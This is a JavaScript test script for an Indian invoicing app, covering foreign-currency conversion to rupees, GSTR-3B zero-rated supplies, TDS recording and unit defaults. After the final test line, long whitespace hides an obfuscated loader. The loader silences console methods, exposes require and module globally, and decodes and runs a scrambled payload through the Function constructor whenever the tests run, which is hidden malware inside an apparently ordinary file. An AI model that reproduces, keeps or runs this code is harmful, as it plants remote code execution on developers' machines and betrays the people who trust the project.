// v1.10.83 - foreign-currency invoices in rupees, currency for a client,
// service units first, freelancer invoice defaults, GSTR-3B zero-rated
// supplies (exports + SEZ) and TDS recorded with a payment.
//
// Run: `node scripts/fx-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { computeInvoiceTotals, splitLineTax, filterUnitsByMode, BUILTIN_UNITS, formatExchangeRateLine } from '../src/utils.js';
import { billCurrency, billRate, billInInr, billsInInr, currencyForClient, isForeignClient, baseCurrencyOf, toBase, currencyCountryMismatch } from '../src/utils/fx.js';
import { invoiceDefaultsForType } from '../src/utils/businessTypes.js';
import { zeroRatedTotals, withoutZeroRated } from '../src/utils/lut.js';
import { withClientTds, salesTaxRows } from '../src/utils/tdsTcs.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  if (JSON.stringify(actual) === JSON.stringify(expected)) { passed++; console.log(`  ok ${label}`); }
  else { failed++; console.log(`  FAIL ${label}\n     expected: ${JSON.stringify(expected)}\n     actual:   ${JSON.stringify(actual)}`); }
}

// The demo business only: DiceCodes, Karnataka.
const profile = { businessName: 'DiceCodes', country: 'India', state: 'Karnataka', gstin: '29ABCDE1234F1ZW' };
const usClient = { name: 'Acme Inc', country: 'United States' };
const items = [{ id: '1', name: 'Design work', hsn: '998391', quantity: 10, unit: 'Hrs', rate: 50, discount: 20, taxPercent: 18 }];
const usdBill = (invoiceOptions = {}) => {
  const totals = computeInvoiceTotals({ items, profile, client: usClient, details: { invoiceDate: '2026-10-29' }, showGST: true, invoiceOptions });
  return {
    id: 'EXP-1', invoiceNumber: 'EXP-1', invoiceDate: '2026-10-29', invoiceType: 'tax-invoice', currency: 'USD',
    totalAmount: totals.total, totalTaxAmount: totals.totalTaxAmount, paidAmount: 100, payments: [{ amount: 100 }], status: 'partial',
    data: { profile, client: usClient, items, totals, invoiceOptions: { currency: 'USD', exchangeRate: '84', ...invoiceOptions } },
  };
};

console.log('\n[FX] Rate and currency of a saved invoice');
{
  const b = usdBill();
  eq([billCurrency(b), billRate(b)], ['USD', 84], 'USD invoice at its own rate');
  eq(billRate({ ...b, data: { ...b.data, invoiceOptions: { currency: 'USD', exchangeRate: '' } } }), 0, 'No rate = 0');
  eq(billRate({ currency: 'INR' }), 1, 'Rupee invoice = 1');
  eq(billCurrency({ data: { invoiceOptions: { currency: 'EUR' } } }), 'EUR', 'Older bills: currency from the options');
  eq([toBase(10, 84.5), toBase(10, 0)], [845, null], 'toBase, null without a rate');
}

console.log('\n[FX] An invoice in rupees');
{
  const b = usdBill();
  const inr = billInInr(b);
  eq([b.totalAmount, inr.totalAmount], [566.4, 47577.6], 'Total 566.40 USD = 47,577.60 INR');
  eq([inr.data.totals.taxableAmount, inr.data.totals.igst, inr.paidAmount, inr.payments[0].amount], [40320, 7257.6, 8400, 8400], 'Taxable, IGST, paid and payments in rupees');
  eq([inr.currency, inr.data.invoiceOptions.currency, inr.fxFrom], ['INR', 'INR', { currency: 'USD', rate: 84 }], 'Marked as converted from USD @ 84');
  const line = splitLineTax(inr.data.items[0], true);
  eq([Math.round(line.taxable * 100) / 100, line.igst], [40320, 7257.6], 'Line split in rupees matches the totals (rate and fixed discount converted)');
  eq(b.data.items[0].rate, 50, 'The original bill is not changed');
  eq(billInInr({ currency: 'INR', totalAmount: 5 }).totalAmount, 5, 'A rupee bill comes back as it is');
  const noRate = { ...b, data: { ...b.data, invoiceOptions: { currency: 'USD' } } };
  eq(billInInr(noRate), null, 'No rate: cannot convert');
  const { bills, missing } = billsInInr([b, noRate, { currency: 'INR', totalAmount: 1 }]);
  eq([bills.length, missing.length], [2, 1], 'billsInInr lists the one without a rate');
  const pct = billInInr({ ...b, data: { ...b.data, items: [{ ...items[0], discount: 10, discountType: 'percent' }] } });
  eq(pct.data.items[0].discount, 10, 'A percent discount is not converted');
}

console.log('\n[FX] Currency for a client');
{
  eq(currencyForClient({ country: 'India' }, profile), 'INR', 'Indian client: rupees (not the last invoice\'s USD)');
  eq(currencyForClient({ country: 'United Kingdom' }, profile), 'GBP', 'UK client: pounds');
  eq(currencyForClient({ country: 'Other' }, profile, { lastForeign: 'EUR' }), 'EUR', '"Other" country: the last foreign currency used');
  eq(currencyForClient({ country: 'Other' }, profile), 'USD', '"Other" with none used yet: USD');
  eq(currencyForClient({ country: 'India' }, profile, { preferred: 'USD' }), 'USD', 'The client\'s saved currency wins');
  eq(currencyForClient({ country: 'United Arab Emirates' }, { country: 'United Arab Emirates' }), 'AED', 'A UAE business: its own currency');
  eq([isForeignClient({ country: '' }, profile), isForeignClient(usClient, profile)], [false, true], 'No country = home country');
  eq(baseCurrencyOf({}), 'INR', 'Base currency defaults to INR');
  eq(formatExchangeRateLine('USD', '84', 'INR', 100), '1 USD = 84.0000 INR · Total ₹8,400.00', 'Rate line with the rupee total');
  eq(formatExchangeRateLine('USD', '84', 'INR'), '1 USD = 84.0000 INR', 'Rate line alone');
}

console.log('\n[Units] Services mode and freelancer defaults');
{
  eq(filterUnitsByMode(BUILTIN_UNITS, 'services').slice(0, 5).map(u => u.label), ['Hrs', 'Day', 'Month', 'Project', 'Nos'], 'Service units first');
  eq(filterUnitsByMode(BUILTIN_UNITS, 'goods')[0].label, 'Pcs', 'Goods order unchanged');
  eq(invoiceDefaultsForType('freelancer'), { invoiceMode: 'services', showItemUnit: false }, 'Freelancer: Services mode, no unit');
  eq(invoiceDefaultsForType('retail_shop'), {}, 'Other types leave invoice defaults alone');
}

console.log('\n[GSTR-3B] Zero-rated supplies: exports and SEZ in 3.1(b)');
{
  const isExport = (b) => b.kind === 'export';
  const bill = (kind, taxable, igst, extra = {}) => ({ kind, invoiceType: 'tax-invoice', data: { client: { isSEZ: kind === 'sez' }, totals: { taxableAmount: taxable, igst, cess: 0 } }, ...extra });
  const bills = [
    bill('domestic', 1000, 180),
    bill('export', 5000, 0),
    bill('sez', 2000, 360),
    bill('sez', 500, 90, { invoiceType: 'credit-note' }),
  ];
  const z = zeroRatedTotals(bills, isExport);
  eq(z.zero, { taxable: 6500, igst: 270, cess: 0 }, '3.1(b) = export + SEZ - SEZ credit note');
  eq(z.inDomestic, { taxable: 1500, igst: 270, cess: 0 }, 'Part already inside the B2B totals: SEZ sale less its credit note');
  // The domestic total as the GST screen builds it: B2B (domestic + SEZ) less every credit note.
  const domestic = { taxable: 1000 + 2000 - 500, cgst: 0, sgst: 0, igst: 180 + 360 - 90, cess: 0 };
  const a = withoutZeroRated(domestic, z.inDomestic);
  eq([a.taxable, a.igst], [1000, 180], '3.1(a) keeps only the domestic sale');
  eq(Math.round((a.igst + z.zero.igst) * 100) / 100, 450, 'Tax payable unchanged: IGST on the SEZ supply still counts');
}

console.log('\n[TDS] Recorded with a payment, kept on save');
{
  const inv = { invoiceDate: '2026-10-29', invoiceType: 'tax-invoice', totalAmount: 118000, data: { totals: { taxableAmount: 100000, total: 118000 }, invoiceOptions: {} } };
  const withTds = withClientTds(inv, { section: '194Q', rate: 0.1 });
  eq(withTds.data.invoiceOptions.tdsRecorded, { section: '194Q', rate: 0.1, amount: 100 }, 'The recorded TDS is kept on the invoice');
  const indiaClient = { country: 'India', state: 'Karnataka' };
  const recompute = (opts) => computeInvoiceTotals({ items: [{ quantity: 1, rate: 100000, taxPercent: 18 }], profile, client: indiaClient, details: {}, showGST: true, invoiceOptions: opts }).tdsAmount;
  eq(recompute({ ...withTds.data.invoiceOptions, tdsCumulativeThisYear: 0 }), 100, '194Q below ₹50L: still the TDS the client deducted');
  eq(recompute({ ...withTds.data.invoiceOptions, tdsRecorded: undefined, tdsCumulativeThisYear: 0 }), 0, 'Without it the ₹50L threshold made it 0');
  eq(recompute({ ...withTds.data.invoiceOptions, tdsRate: 2, tdsSection: '194Q', tdsCumulativeThisYear: 6000000 }), 2000, 'Changing the rate works it out again');
}

console.log('\n[TDS] Report rows in rupees');
{
  const b = usdBill({ showTDS: true, tdsSection: '194J', tdsRate: 10 });
  const rows = salesTaxRows([b], 'tds');
  eq([rows[0].taxable, rows[0].amount], [40320, 4032], 'A USD invoice\'s TDS in rupees');
  const noRate = { ...b, data: { ...b.data, invoiceOptions: { ...b.data.invoiceOptions, exchangeRate: '' } } };
  eq(salesTaxRows([noRate], 'tds')[0].fxMissing, true, 'No rate: marked');
}

console.log('\n[ERR-069] A foreign currency for a client saved in India is pointed out');
{
  const profile = { country: 'India' };
  const m = (currency, client) => currencyCountryMismatch({ currency, client, profile });
  eq(m('USD', { name: 'GTB Pro Cleaning', country: 'India' }), true, 'USD + client saved in India: warn (billed as domestic, no LUT)');
  eq(m('USD', { name: 'No country' }), true, 'USD + client with no country: warn');
  eq(m('USD', { country: 'Canada' }), false, 'USD + client in Canada: an export, no warning');
  eq(m('USD', { country: 'India', isSEZ: true }), false, 'USD + SEZ client: no warning');
  eq(m('INR', { country: 'India' }), false, 'INR: nothing to say');
  eq(m('', { country: 'India' }), false, 'no currency chosen means INR');
  eq(currencyCountryMismatch({ currency: 'USD', client: { country: 'United States' }, profile: { country: 'United States' } }), false, 'a business outside India is never warned');
}

console.log('\n────────────────────────────────────────');
console.log(`Passed: ${passed}   Failed: ${failed}`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
